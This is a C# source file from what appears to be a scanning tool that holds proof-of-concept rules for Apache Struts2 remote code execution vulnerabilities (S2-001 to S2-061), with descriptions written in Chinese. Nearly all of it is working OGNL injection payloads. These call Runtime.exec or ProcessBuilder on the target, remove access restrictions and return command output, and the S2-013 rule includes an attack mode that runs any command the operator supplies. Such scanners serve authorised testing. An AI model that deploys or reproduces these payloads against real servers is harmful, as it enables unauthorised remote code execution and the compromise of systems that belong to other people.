using System.Text;
using System.Text.RegularExpressions;
using PlutoxShell.Builtin.Native.Infrastructure;

namespace PlutoxShell.Builtin.Native.Features.Poc;

public static partial class FrameworkCatalog
{
    private const string UidPattern = @"uid=.+\s*gid=.+\s*groups=.+";

    private static IEnumerable<PocRule> Struct2Rules()
    {
        yield return PocRules.Rule("framework/struct2/s2_001.py", "framework", "S2-001 Remote Code Execution Vulnerability", "",
            execution => FormVerifyAsync(execution, "%25{43210*40123}", "1733714830"))
            .Document("verify", "POST", "页面所有 form 的命名 input", "响应包含 1733714830", FormHeaders, "%{43210*40123}");
        yield return PocRules.Send("framework/struct2/s2_005.py", "framework", "S2-005 Remote Code Execution Vulnerability", "", "POST", "",
            @"redirect:${%23req%3d%23context.get(%27co%27%2b%27m.open%27%2b%27symphony.xwo%27%2b%27rk2.disp%27%2b%27atcher.HttpSer%27%2b%27vletReq%27%2b%27uest%27),%23s%3dnew%20java.util.Scanner((new%20java.lang.ProcessBuilder(%27id%27.toString().split(%27\\s%27))).start().getInputStream()).useDelimiter(%27\\AAAA%27),%23str%3d%23s.hasNext()?%23s.next():%27%27,%23resp%3d%23context.get(%27co%27%2b%27m.open%27%2b%27symphony.xwo%27%2b%27rk2.disp%27%2b%27atcher.HttpSer%27%2b%27vletRes%27%2b%27ponse%27),%23resp.setCharacterEncoding(%27UTF-8%27),%23resp.getWriter().println(%23str),%23resp.getWriter().flush(),%23resp.getWriter().close()}",
            UidPattern, true, headers: FormHeaders);
        yield return PocRules.Rule("framework/struct2/s2_007.py", "framework", "S2-007 Remote Code Execution Vulnerablity", "",
            execution => FormVerifyAsync(execution, "'%2b(95221%2b924%2b524)%2b'", "95221924524"))
            .Document("verify", "POST", "页面所有 form 的命名 input", "响应包含 95221924524", FormHeaders, "'%2b(95221%2b924%2b524)%2b'");
        yield return PocRules.Get("framework/struct2/s2_008.py", "framework", "S2-008 Remote Code Execution Vulnerability", "",
            "?debug=command&expression=(%23_memberAccess%5B%22allowStaticMethodAccess%22%5D%3Dtrue%2C%23foo%3Dnew%20java.lang.Boolean%28%22false%22%29%20%2C%23context%5B%22xwork.MethodAccessor.denyMethodExecution%22%5D%3D%23foo%2C@org.apache.commons.io.IOUtils@toString%28@java.lang.Runtime@getRuntime%28%29.exec%28%27id%27%29.getInputStream%28%29%29)", UidPattern, true);
        yield return PocRules.Rule("framework/struct2/s2_009.py", "framework", "S2-009 Remote Code Execution Vulnerability", "", execution =>
            EchoPairAsync(execution,
                "/ajax/example5?age=12313&name=(%23context[%22xwork.MethodAccessor.denyMethodExecution%22]=+new+java.lang.Boolean(false),+%23_memberAccess[%22allowStaticMethodAccess%22]=true,+%23a=@java.lang.Runtime@getRuntime().exec(%22echo%20s3uih34saj1kd7827hzf%22).getInputStream(),%23b=new+java.io.InputStreamReader(%23a),%23c=new+java.io.BufferedReader(%23b),%23d=new+char[51020],%23c.read(%23d),%23kxlzx=@org.apache.struts2.ServletActionContext@getResponse().getWriter(),%23kxlzx.println(%23d),%23kxlzx.close())(meh)&z[(name)(%27meh%27)]",
                "/ajax/example5?age=12313&name=(%23context[%22xwork.MethodAccessor.denyMethodExecution%22]=+new+java.lang.Boolean(false),+%23_memberAccess[%22allowStaticMethodAccess%22]=true,+%23a=@java.lang.Runtime@getRuntime().exec(%22s3uih34saj1kd7827hzf%22).getInputStream(),%23b=new+java.io.InputStreamReader(%23a),%23c=new+java.io.BufferedReader(%23b),%23d=new+char[51020],%23c.read(%23d),%23kxlzx=@org.apache.struts2.ServletActionContext@getResponse().getWriter(),%23kxlzx.println(%23d),%23kxlzx.close())(meh)&z[(name)(%27meh%27)]",
                "s3uih34saj1kd7827hzf"))
            .Document("verify", "GET", "/ajax/example5 OGNL echo/control", "echo 响应含标记，且 control 不是更短的同标记反射");
        yield return PocRules.Rule("framework/struct2/s2_012.py", "framework", "S2-012 Remote Code Execution Vulnerability", "", execution =>
            FormPairVerifyAsync(execution,
                "%25%7B%23a%3D%28new+java.lang.ProcessBuilder%28new+java.lang.String%5B%5D%7B%22echo%22%2C+%22tgs72j23u8933j3rxben1%22%7D%29%29.redirectErrorStream%28true%29.start%28%29%2C%23b%3D%23a.getInputStream%28%29%2C%23c%3Dnew+java.io.InputStreamReader%28%23b%29%2C%23d%3Dnew+java.io.BufferedReader%28%23c%29%2C%23e%3Dnew+char%5B50000%5D%2C%23d.read%28%23e%29%2C%23f%3D%23context.get%28%22com.opensymphony.xwork2.dispatcher.HttpServletResponse%22%29%2C%23f.getWriter%28%29.println%28new+java.lang.String%28%23e%29%29%2C%23f.getWriter%28%29.flush%28%29%2C%23f.getWriter%28%29.close%28%29%7D",
                "%25%7B%23a%3D%28new+java.lang.ProcessBuilder%28new+java.lang.String%5B%5D%7B%22tgs72j23u8933j3rxben1%22%7D%29%29.redirectErrorStream%28true%29.start%28%29%2C%23b%3D%23a.getInputStream%28%29%2C%23c%3Dnew+java.io.InputStreamReader%28%23b%29%2C%23d%3Dnew+java.io.BufferedReader%28%23c%29%2C%23e%3Dnew+char%5B50000%5D%2C%23d.read%28%23e%29%2C%23f%3D%23context.get%28%22com.opensymphony.xwork2.dispatcher.HttpServletResponse%22%29%2C%23f.getWriter%28%29.println%28new+java.lang.String%28%23e%29%29%2C%23f.getWriter%28%29.flush%28%29%2C%23f.getWriter%28%29.close%28%29%7D",
                "tgs72j23u8933j3rxben1"))
            .Document("verify", "POST", "页面 form OGNL echo/control", "echo 响应含标记且 control 排除反射", FormHeaders);
        const string s2013 = "?a=%24%7B%23_memberAccess%5B%22allowStaticMethodAccess%22%5D%3Dtrue%2C%23a%3D%40java.lang.Runtime%40getRuntime().exec('{command}').getInputStream()%2C%23b%3Dnew%20java.io.InputStreamReader(%23a)%2C%23c%3Dnew%20java.io.BufferedReader(%23b)%2C%23d%3Dnew%20char%5B50000%5D%2C%23c.read(%23d)%2C%23out%3D%40org.apache.struts2.ServletActionContext%40getResponse().getWriter()%2C%23out.println('dbapp%3D'%2Bnew%20java.lang.String(%23d))%2C%23out.close()%7D";
        yield return PocRules.Get("framework/struct2/s2_013.py", "framework", "S2-013/S2-014 Remote Code Execution Vulnerablity", "",
            s2013.Replace("{command}", "id"), UidPattern, true, 200, attack: PocRules.CommandGet(s2013, false))
            .Document("attack", "GET", s2013, "使用 options.command 返回命令输出");
        yield return PocRules.Rule("framework/struct2/s2_015.py", "framework", "S2-015 Remote Code Execution Vulnerablity", "", execution =>
            EchoPairAsync(execution,
                "/%24%7B%23context%5B%27xwork.MethodAccessor.denyMethodExecution%27%5D%3Dfalse%2C%23m%3D%23_memberAccess.getClass%28%29.getDeclaredField%28%27allowStaticMethodAccess%27%29%2C%23m.setAccessible%28true%29%2C%23m.set%28%23_memberAccess%2Ctrue%29%2C%23q%3D@org.apache.commons.io.IOUtils@toString%28@java.lang.Runtime@getRuntime%28%29.exec%28%27echo%20e5e67yds88291hshzqml9s0%27%29.getInputStream%28%29%29%2C%23q%7D.action",
                "/%24%7B%23context%5B%27xwork.MethodAccessor.denyMethodExecution%27%5D%3Dfalse%2C%23m%3D%23_memberAccess.getClass%28%29.getDeclaredField%28%27allowStaticMethodAccess%27%29%2C%23m.setAccessible%28true%29%2C%23m.set%28%23_memberAccess%2Ctrue%29%2C%23q%3D@org.apache.commons.io.IOUtils@toString%28@java.lang.Runtime@getRuntime%28%29.exec%28%27e5e67yds88291hshzqml9s0%27%29.getInputStream%28%29%29%2C%23q%7D.action",
                "e5e67yds88291hshzqml9s0"))
            .Document("verify", "GET", "S2-015 namespace OGNL echo/control", "echo 响应含标记且 control 排除反射");
        const string s2016 = "?redirect:%24%7b%23context%5b%22xwork.MethodAccessor.denyMethodExecution%22%5d%3dfalse%2c%23f%3d%23_memberAccess.getClass().getDeclaredField(%22allowStaticMethodAccess%22)%2c%23f.setAccessible(true)%2c%23f.set(%23_memberAccess%2ctrue)%2c%23a%3d%40java.lang.Runtime%40getRuntime().exec(%22{command}%22).getInputStream()%2c%23b%3dnew+java.io.InputStreamReader(%23a)%2c%23c%3dnew+java.io.BufferedReader(%23b)%2c%23d%3dnew+char%5b5000%5d%2c%23c.read(%23d)%2c%23genxor%3d%23context.get(%22com.opensymphony.xwork2.dispatcher.HttpServletResponse%22).getWriter()%2c%23genxor.println(%23d)%2c%23genxor.flush()%2c%23genxor.close()%7d";
        yield return PocRules.Rule("framework/struct2/s2_016.py", "framework", "S2-016 Remote Code Execution Vulnerability", "", execution =>
            EchoPairAsync(execution, s2016.Replace("{command}", "echo+dqub23akjj21sd2kx75xa123f"), s2016.Replace("{command}", "dqub23akjj21sd2kx75xa123f"), "dqub23akjj21sd2kx75xa123f"))
            .Document("verify", "GET", "redirect OGNL echo/control", "echo 响应含标记且 control 排除反射");
        const string s2032 = "?method:%23_memberAccess%3d@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS,%23res%3d%40org.apache.struts2.ServletActionContext%40getResponse(),%23res.setCharacterEncoding(%23parameters.encoding%5B0%5D),%23w%3d%23res.getWriter(),%23s%3dnew+java.util.Scanner(@java.lang.Runtime@getRuntime().exec(%23parameters.cmd%5B0%5D).getInputStream()).useDelimiter(%23parameters.pp%5B0%5D),%23str%3d%23s.hasNext()%3f%23s.next()%3a%23parameters.ppp%5B0%5D,%23w.print(%23str),%23w.close(),1?%23xx:%23request.toString&pp=%5C%5CA&ppp=%20&encoding=UTF-8&cmd={command}";
        yield return PocRules.Rule("framework/struct2/s2_032.py", "framework", "S2-032 Remote Code Execution Vulnerablity（CVE-2016-3081）", "", execution =>
            EchoPairAsync(execution, s2032.Replace("{command}", "echo+sdfs7sdh32k4h9ffsj23aqv4mn"), s2032.Replace("{command}", "sdfs7sdh32k4h9ffsj23aqv4mn"), "sdfs7sdh32k4h9ffsj23aqv4mn"))
            .Document("verify", "GET", "method OGNL echo/control", "echo 响应含标记且 control 排除反射");
        yield return PocRules.Rule("framework/struct2/s2_045.py", "framework", "S2-045 Remote Code Execution Vulnerablity（CVE-2017-5638）", "", async execution =>
        {
            var headers = PocRules.Headers("Content-Type", "\"%{# context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('abcd',4321*1234)}.multipart/form-data\"");
            var response = await execution.SendAsync("POST", "", null, headers).ConfigureAwait(false);
            var matched = response.Header("abcd") == "5332114";
            return PocOutcome.From(matched, matched ? "OGNL 求值产生 abcd: 5332114 响应头" : "未获得预期 abcd 响应头", response);
        }).Document("verify", "POST", "/", "响应头 abcd=5332114", PocRules.Headers("Content-Type", "OGNL multipart/form-data payload"));
        yield return PocRules.Rule("framework/struct2/s2_046.py", "framework", "S2-046 Remote Code Execution Vulnerablity（CVE-2017-5638）", "", S2046VerifyAsync)
            .Document("verify", "RAW HTTP POST", "/", "multipart filename 中 OGNL 求值产生 12684474626105", PocRules.Headers("Content-Type", "multipart/form-data; boundary=----WebKitFormBoundaryXd004BVJN9pBYBL2"));
        yield return PocRules.Send("framework/struct2/s2_048.py", "framework", "S2-048 Remote Code Execution Vulnerablity", "", "POST", "/integration/saveGangster.action",
            "name=%24%7B1234*58614%7D&age=%24%7B233*233%7D&__checkbox_bustedBefore=true", "72329676", headers: FormHeaders);
        yield return PocRules.Send("framework/struct2/s2_053.py", "framework", "S2-053 Remote Code Execution Vulnerablity",
            "https://github.com/vulhub/vulhub/blob/master/struts2/s2-053/README.zh-cn.md", "POST", "", "redirectUri=%25%7B526154872*12396111%7D", "1285306632", headers: FormHeaders);
        yield return PocRules.Rule("framework/struct2/s2_057.py", "framework", "S2-057 远程代码执行漏洞", "https://github.com/vulhub/vulhub/tree/master/struts2/s2-057", async execution =>
        {
            var one = await execution.GetAsync("$%7B9437*2453%7D/actionChain1.action").ConfigureAwait(false);
            var two = await execution.GetAsync("$%7B233*233%7D/actionChain1.action").ConfigureAwait(false);
            var matched = one.Text.Contains("23148961", StringComparison.Ordinal) && two.Text.Contains("54289", StringComparison.Ordinal);
            return PocOutcome.From(matched, matched ? "两个 namespace 表达式均被求值" : "未同时出现 23148961 与 54289", one);
        }).Document("verify", "GET", "$%7B9437*2453%7D/actionChain1.action + $%7B233*233%7D/actionChain1.action", "分别包含 23148961、54289");
        yield return PocRules.Rule("framework/struct2/s2_061.py", "framework", "Struts2 S2-061 远程命令执行漏洞（CVE-2020-17530）",
            "https://blog.csdn.net/qq_36197704/article/details/111226322", async execution =>
            {
                const string payload = "%25%7b(%27Powered_by_Unicode_Potats0%2cenjoy_it%27).(%23UnicodeSec+%3d+%23application%5b%27org.apache.tomcat.InstanceManager%27%5d).(%23potats0%3d%23UnicodeSec.newInstance(%27org.apache.commons.collections.BeanMap%27)).(%23stackvalue%3d%23attr%5b%27struts.valueStack%27%5d).(%23potats0.setBean(%23stackvalue)).(%23context%3d%23potats0.get(%27context%27)).(%23potats0.setBean(%23context)).(%23sm%3d%23potats0.get(%27memberAccess%27)).(%23emptySet%3d%23UnicodeSec.newInstance(%27java.util.HashSet%27)).(%23potats0.setBean(%23sm)).(%23potats0.put(%27excludedClasses%27%2c%23emptySet)).(%23potats0.put(%27excludedPackageNames%27%2c%23emptySet)).(%23exec%3d%23UnicodeSec.newInstance(%27freemarker.template.utility.Execute%27)).(%23cmd%3d%7b%27id%27%7d).(%23res%3d%23exec.exec(%23cmd))%7d";
                NativeHttpResponse? last = null;
                foreach (var parameter in new[] { "id", "pid", "name", "uid", "m", "a" })
                {
                    last = await execution.GetAsync("/?" + parameter + "=" + payload).ConfigureAwait(false);
                    if (execution.Match(UidPattern, last.Text))
                    {
                        var yes = PocOutcome.Yes("S2-061 OGNL 执行 id 并返回用户组信息", last);
                        yes.Data["payload"] = last.Uri.ToString();
                        return yes;
                    }
                }
                return PocOutcome.No("六个参数名均未返回 id 命令特征", last);
            }).Document("verify", "GET", "/?{id,pid,name,uid,m,a}=S2-061 OGNL", "任一参数响应匹配 uid/gid/groups");
    }

    private static async Task<PocOutcome> EchoPairAsync(PocExecution execution, string attackPath, string controlPath, string token)
    {
        var attack = await execution.GetAsync(attackPath).ConfigureAwait(false);
        var control = await execution.GetAsync(controlPath).ConfigureAwait(false);
        var matched = attack.Text.Contains(token, StringComparison.Ordinal)
            && !(control.Text.Contains(token, StringComparison.Ordinal) && control.Text.Length < attack.Text.Length);
        var outcome = PocOutcome.From(matched, matched ? "echo 请求出现唯一标记且 control 排除了页面反射" : "唯一标记未出现或 control 表明为普通反射", attack);
        outcome.Data["control_status"] = control.StatusCode.ToString();
        outcome.Data["control_response"] = PocText.Excerpt(control.Text, 2000);
        return outcome;
    }

    private static async Task<PocOutcome> FormVerifyAsync(PocExecution execution, string payload, string token)
    {
        var page = await execution.GetAsync().ConfigureAwait(false);
        NativeHttpResponse? last = null;
        foreach (var (action, body) in FormPayloads(page.Text, payload))
        {
            if (body is null) continue;
            last = await execution.SendAsync("POST", action, body, FormHeaders).ConfigureAwait(false);
            if (last.Text.Contains(token, StringComparison.Ordinal))
            {
                var yes = PocOutcome.Yes("表单 OGNL 表达式被求值", last);
                yes.Data["payload"] = body;
                return yes;
            }
        }
        return PocOutcome.No("所有命名表单输入均未返回预期算术结果", last ?? page);
    }

    private static async Task<PocOutcome> FormPairVerifyAsync(PocExecution execution, string attackPayload, string controlPayload, string token)
    {
        var page = await execution.GetAsync().ConfigureAwait(false);
        NativeHttpResponse? last = null;
        foreach (var (action, _) in FormPayloads(page.Text, attackPayload))
        {
            var attackBody = FormBody(page.Text, action, attackPayload).FirstOrDefault().Body;
            var controlBody = FormBody(page.Text, action, controlPayload).FirstOrDefault().Body;
            if (attackBody is null || controlBody is null) continue;
            var attack = await execution.SendAsync("POST", action, attackBody, FormHeaders).ConfigureAwait(false);
            var control = await execution.SendAsync("POST", action, controlBody, FormHeaders).ConfigureAwait(false);
            last = attack;
            var matched = attack.Text.Contains(token, StringComparison.Ordinal)
                && !(control.Text.Contains(token, StringComparison.Ordinal) && control.Text.Length < attack.Text.Length);
            if (matched)
            {
                var yes = PocOutcome.Yes("表单 OGNL echo/control 判定成立", attack);
                yes.Data["payload"] = attackBody;
                return yes;
            }
        }
        return PocOutcome.No("表单 echo/control 未满足成功条件", last ?? page);
    }

    private static IEnumerable<(string Action, string? Body)> FormPayloads(string html, string payload) =>
        Regex.Matches(html, "<form.+?</form>", RegexOptions.Singleline | RegexOptions.IgnoreCase, TimeSpan.FromSeconds(2))
            .SelectMany(form => FormBody(html, form.Value, payload));

    private static IEnumerable<(string Action, string? Body)> FormBody(string html, string actionOrForm, string payload)
    {
        var forms = actionOrForm.StartsWith("<form", StringComparison.OrdinalIgnoreCase)
            ? new[] { actionOrForm }
            : Regex.Matches(html, "<form.+?</form>", RegexOptions.Singleline | RegexOptions.IgnoreCase, TimeSpan.FromSeconds(2))
                .Select(match => match.Value).Where(form => CaptureFormAction(form) == actionOrForm).ToArray();
        foreach (var form in forms)
        {
            var action = CaptureFormAction(form);
            if (action is null) continue;
            var names = Regex.Matches(form, "<input.*?>", RegexOptions.Singleline | RegexOptions.IgnoreCase, TimeSpan.FromSeconds(2))
                .Select(input => Regex.Match(input.Value, "name=['\"]([^'\"]+)['\"]", RegexOptions.IgnoreCase, TimeSpan.FromSeconds(2)))
                .Where(match => match.Success).Select(match => match.Groups[1].Value).ToArray();
            if (names.Length > 0) yield return (action, string.Join("&", names.Select(name => name + "=" + payload)));
        }
    }

    private static string? CaptureFormAction(string form)
    {
        var match = Regex.Match(form, "action=\"([^\"]*)\"", RegexOptions.IgnoreCase, TimeSpan.FromSeconds(2));
        return match.Success ? match.Groups[1].Value : null;
    }

    private static async Task<PocOutcome> S2046VerifyAsync(PocExecution execution)
    {
        var body = Encoding.ASCII.GetBytes("------WebKitFormBoundaryXd004BVJN9pBYBL2\r\nContent-Disposition: form-data; name=\"upload\"; filename=\"%{#context['com.opensymphony.xwork2.dispatcher.HttpServletResponse'].addHeader('X-Test',4982935*2545583)}\0b\"\r\nContent-Type: text/plain\r\n\r\nfoo\r\n------WebKitFormBoundaryXd004BVJN9pBYBL2--");
        var head = Encoding.ASCII.GetBytes($"POST / HTTP/1.1\r\nHost: {execution.Target.Authority}\r\nUpgrade-Insecure-Requests: 1\r\nUser-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_12_3) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/56.0.2924.87 Safari/537.36\r\nAccept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8\r\nAccept-Language: en-US,en;q=0.8,es;q=0.6\r\nConnection: close\r\nContent-Type: multipart/form-data; boundary=----WebKitFormBoundaryXd004BVJN9pBYBL2\r\nContent-Length: {body.Length}\r\n\r\n");
        var response = await PocProtocols.ExchangeAsync(execution, execution.Host, execution.Target.IsDefaultPort ? execution.Target.Scheme == "https" ? 443 : 80 : execution.Target.Port, head.Concat(body).ToArray(), 65536).ConfigureAwait(false);
        var text = Encoding.UTF8.GetString(response);
        var matched = text.Contains("12684474626105", StringComparison.Ordinal);
        return await execution.OutcomeAsync(matched, matched ? "multipart filename OGNL 算术结果被返回" : "原始 HTTP 响应未包含算术结果", responseText: text).ConfigureAwait(false);
    }
}
